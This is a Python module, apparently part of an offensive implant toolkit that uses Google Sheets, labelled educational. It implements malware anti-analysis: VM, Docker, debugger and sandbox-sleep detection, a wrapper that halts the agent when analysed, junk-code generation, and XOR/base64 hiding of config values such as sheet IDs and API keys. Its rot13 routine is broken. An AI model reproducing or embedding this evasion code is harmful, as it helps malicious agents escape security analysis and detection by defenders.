"""
Code obfuscation and anti-detection techniques
Developed by Johannes

EDUCATIONAL USE ONLY - For learning offensive security techniques
"""
import base64
import random
import string
import time
from pathlib import Path
import sys
_project_root = str(Path(__file__).parent.parent)
if _project_root not in sys.path:
    sys.path.insert(0, _project_root)


class Obfuscator:
    """Basic code obfuscation techniques"""

    @staticmethod
    def encode_string(text: str, method: str = 'base64') -> str:
        """
        Encode string with various methods

        Methods:
        - base64: Standard Base64 encoding
        - hex: Hexadecimal encoding
        - rot13: ROT13 cipher (simple)
        """
        if method == 'base64':
            return base64.b64encode(text.encode()).decode()
        elif method == 'hex':
            return text.encode().hex()
        elif method == 'rot13':
            return text.encode().decode('rot13')
        else:
            return text

    @staticmethod
    def decode_string(encoded: str, method: str = 'base64') -> str:
        """Decode obfuscated string"""
        if method == 'base64':
            return base64.b64decode(encoded.encode()).decode()
        elif method == 'hex':
            return bytes.fromhex(encoded).decode()
        elif method == 'rot13':
            return encoded.encode().decode('rot13')
        else:
            return encoded

    @staticmethod
    def random_string(length: int = 8) -> str:
        """Generate random string for variable names"""
        return ''.join(random.choices(string.ascii_lowercase, k=length))

    @staticmethod
    def add_junk_code() -> str:
        """Generate junk code to confuse static analysis"""
        junk_operations = [
            f"_junk_{random.randint(1000, 9999)} = {random.randint(1, 100)} * {random.randint(1, 100)}",
            f"_tmp_{random.randint(1000, 9999)} = '{Obfuscator.random_string()}'",
            f"_var_{random.randint(1000, 9999)} = {random.random()}",
        ]
        return random.choice(junk_operations)


class AntiDetection:
    """Anti-detection and evasion techniques"""

    @staticmethod
    def check_vm() -> bool:
        """
        Check if running in a virtual machine
        Returns True if VM detected
        """
        vm_indicators = []

        # Check for common VM artifacts
        try:
            import platform
            system = platform.system()

            if system == 'Linux':
                # Check for common VM files
                vm_files = [
                    '/proc/vz',
                    '/proc/xen',
                    '/.dockerenv'
                ]
                for file_path in vm_files:
                    if Path(file_path).exists():
                        vm_indicators.append(f"VM file found: {file_path}")

            elif system == 'Windows':
                # Check for VM-related registry keys (would require winreg)
                pass

            # Check for low resource systems (potential sandbox)
            try:
                import psutil
                cpu_count = psutil.cpu_count()
                memory_gb = psutil.virtual_memory().total / (1024**3)

                if cpu_count < 2:
                    vm_indicators.append("Low CPU count (< 2 cores)")
                if memory_gb < 2:
                    vm_indicators.append("Low memory (< 2GB)")
            except ImportError:
                pass

        except Exception as e:
            print(f"[!] VM check error: {e}")

        return len(vm_indicators) > 0

    @staticmethod
    def check_debugger() -> bool:
        """
        Check if a debugger is attached
        Returns True if debugger detected
        """
        # Simple check for Python debugger
        import sys
        return hasattr(sys, 'gettrace') and sys.gettrace() is not None

    @staticmethod
    def sleep_evasion(duration: int = 60):
        """
        Sleep evasion technique
        Many sandboxes skip/accelerate sleep calls
        This checks if sleep actually took the expected time
        """
        start = time.time()
        time.sleep(duration)
        elapsed = time.time() - start

        # If sleep was skipped/accelerated, likely in sandbox
        if elapsed < (duration * 0.9):
            return True  # Sandbox detected

        return False

    @staticmethod
    def check_internet_connectivity() -> bool:
        """Check if internet is available (sandboxes may block)"""
        try:
            import socket
            socket.create_connection(("8.8.8.8", 53), timeout=3)
            return True
        except OSError:
            return False

    @staticmethod
    def should_execute() -> tuple[bool, str]:
        """
        Combined check to determine if agent should execute
        Returns: (should_run, reason)
        """
        checks = []

        # VM check
        if AntiDetection.check_vm():
            return False, "VM/Sandbox detected"

        # Debugger check
        if AntiDetection.check_debugger():
            return False, "Debugger detected"

        # Internet connectivity (optional - depends on use case)
        if not AntiDetection.check_internet_connectivity():
            return False, "No internet connectivity"

        return True, "All checks passed"


class StringObfuscation:
    """Advanced string obfuscation techniques"""

    @staticmethod
    def xor_encrypt(data: bytes, key: bytes) -> bytes:
        """XOR encryption (simple but effective for obfuscation)"""
        return bytes([b ^ key[i % len(key)] for i, b in enumerate(data)])

    @staticmethod
    def xor_decrypt(data: bytes, key: bytes) -> bytes:
        """XOR decryption"""
        return StringObfuscation.xor_encrypt(data, key)  # XOR is symmetric

    @staticmethod
    def obfuscate_config(config: dict, key: str = None) -> dict:
        """
        Obfuscate configuration dictionary
        Useful for hiding API keys, sheet IDs, etc.
        """
        if key is None:
            key = "aptsheet_default_key"

        key_bytes = key.encode()
        obfuscated = {}

        for k, v in config.items():
            if isinstance(v, str):
                encrypted = StringObfuscation.xor_encrypt(v.encode(), key_bytes)
                obfuscated[k] = base64.b64encode(encrypted).decode()
            else:
                obfuscated[k] = v

        return obfuscated

    @staticmethod
    def deobfuscate_config(obfuscated: dict, key: str = None) -> dict:
        """Deobfuscate configuration dictionary"""
        if key is None:
            key = "aptsheet_default_key"

        key_bytes = key.encode()
        config = {}

        for k, v in obfuscated.items():
            if isinstance(v, str):
                try:
                    encrypted = base64.b64decode(v.encode())
                    decrypted = StringObfuscation.xor_decrypt(encrypted, key_bytes)
                    config[k] = decrypted.decode()
                except:
                    config[k] = v
            else:
                config[k] = v

        return config


def anti_analysis_wrapper(func):
    """
    Decorator to add anti-analysis checks before function execution
    """
    def wrapper(*args, **kwargs):
        # Check if we should execute
        should_run, reason = AntiDetection.should_execute()

        if not should_run:
            print(f"[!] Execution blocked: {reason}")
            return None

        # Add random delay
        time.sleep(random.uniform(1, 3))

        # Execute function
        return func(*args, **kwargs)

    return wrapper


# Example usage
if __name__ == '__main__':
    print("=== Code Obfuscation Demo ===\n")

    # String obfuscation
    obf = Obfuscator()
    original = "MASTER_SHEET_ID"
    encoded = obf.encode_string(original, 'base64')
    print(f"Original: {original}")
    print(f"Encoded: {encoded}")
    print(f"Decoded: {obf.decode_string(encoded, 'base64')}")

    print("\n=== Anti-Detection Checks ===\n")

    # Anti-detection checks
    ad = AntiDetection()

    print(f"VM Detected: {ad.check_vm()}")
    print(f"Debugger Detected: {ad.check_debugger()}")
    print(f"Internet Available: {ad.check_internet_connectivity()}")

    should_run, reason = ad.should_execute()
    print(f"\nShould Execute: {should_run} ({reason})")

    print("\n=== Config Obfuscation ===\n")

    # Config obfuscation
    config = {
        "sheet_id": "1hI8dd_Mkn0d90uzi0cP_ih3D7IbrbK5P8cDNoxKfZ4U",
        "agent_name": "test_agent",
        "interval": 10
    }

    obfuscated = StringObfuscation.obfuscate_config(config, "secret_key")
    print(f"Original config: {config}")
    print(f"Obfuscated: {obfuscated}")

    deobfuscated = StringObfuscation.deobfuscate_config(obfuscated, "secret_key")
    print(f"Deobfuscated: {deobfuscated}")
